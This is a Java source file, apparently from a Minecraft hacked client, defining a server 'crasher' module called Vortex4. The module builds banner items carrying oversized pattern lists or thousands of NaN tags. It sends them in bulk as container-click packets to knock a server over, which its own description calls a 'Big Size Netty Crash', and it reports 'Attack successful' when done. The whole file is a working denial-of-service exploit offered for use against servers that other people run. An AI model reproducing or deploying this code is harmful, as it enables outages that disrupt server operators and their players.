package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Optional;
import java.util.Random;
import net.minecraft.nbt.CompoundTag;
import net.minecraft.nbt.ListTag;
import net.minecraft.network.protocol.game.ServerboundContainerClickPacket;
import net.minecraft.world.inventory.ClickType;
import net.minecraft.world.item.Items;
import us.whitedev.crashers.Crasher;
import us.whitedev.gui.clickgui.ClickGui;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataBannerPatterns;
import us.whitedev.protocol.components.objects.ItemStack;
import us.whitedev.protocol.components.objects.ItemType;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

public class Vortex4
implements Crasher {
    private static final String METHOD_NAME = "Vortex4";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int size = Integer.parseInt(args[3]);
        String type = args[4].toLowerCase(Locale.ROOT);
        this.setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + (ClickGui.IS_VISIBLE ? this.getName() : "******"), true);
        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol) && type.equals("normal")) {
            ItemStack itemStack = this.getDataLegitBanner(size, protocol);
            PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10, PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK, itemStack, new Int2ObjectArrayMap<ItemStack>()), packets);
        } else {
            net.minecraft.world.item.ItemStack itemStack = this.getBannerStack(size, type);
            for (int i = 0; i < packets; ++i) {
                PacketHelper.send(new ServerboundContainerClickPacket(0, 0, 20, 0, ClickType.PICKUP_ALL, itemStack, new Int2ObjectOpenHashMap<net.minecraft.world.item.ItemStack>()));
            }
        }
        this.setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private net.minecraft.world.item.ItemStack getBannerStack(int size, String propType) {
        CompoundTag rootTag = new CompoundTag();
        if (propType.equals("normal")) {
            CompoundTag blockEntityTag = this.getLegitBanner(size);
            rootTag.put("BlockEntityTag", blockEntityTag);
        } else {
            for (int i = 0; i < size; ++i) {
                rootTag.putDouble(String.valueOf(i), Double.NaN);
            }
        }
        return new net.minecraft.world.item.ItemStack(Items.BLUE_BANNER, 1, Optional.of(rootTag));
    }

    private CompoundTag getLegitBanner(int size) {
        CompoundTag blockEntityTag = new CompoundTag();
        ListTag patterns = new ListTag();
        Random random = new Random();
        for (int i = 0; i < size; ++i) {
            CompoundTag pattern = new CompoundTag();
            pattern.putString("Pattern", "sku");
            pattern.putInt("Color", random.nextInt(1, 13));
            patterns.add(pattern);
        }
        blockEntityTag.put("Patterns", patterns);
        blockEntityTag.putString("id", "banner");
        return blockEntityTag;
    }

    private ItemStack getDataLegitBanner(int size, int protocol) {
        ArrayList<DataBannerPatterns.BannerPattern> patternList = new ArrayList<DataBannerPatterns.BannerPattern>();
        for (int i = 0; i < size; ++i) {
            patternList.add(new DataBannerPatterns.BannerPattern(new DataBannerPatterns.Pattern("triangle_top", ""), 1));
        }
        DataBannerPatterns dataBannerPatterns = new DataBannerPatterns(patternList);
        DataComponents dataComponents = new DataComponents();
        dataComponents.put(dataBannerPatterns);
        return new ItemStack(ItemType.WHITE_BANNER.getId(protocol), 1, dataComponents);
    }

    @Override
    public String getName() {
        return METHOD_NAME;
    }

    @Override
    public boolean getEnabled() {
        return this.enabled;
    }

    @Override
    public void setEnabled(boolean bool) {
        this.enabled = bool;
    }

    @Override
    public List<OptionUtil> getOptions() {
        return List.of(new OptionUtil("Packets", OptionType.INTEGER), new OptionUtil("Size", OptionType.INTEGER), new OptionUtil("Type", OptionType.LIST, new String[]{"Normal", "Overload"}));
    }

    @Override
    public String getArgsUsage() {
        return "packets[100], size[1000], type[Normal]";
    }

    @Override
    public String getDescription() {
        return "Big Size Netty Crash";
    }
}
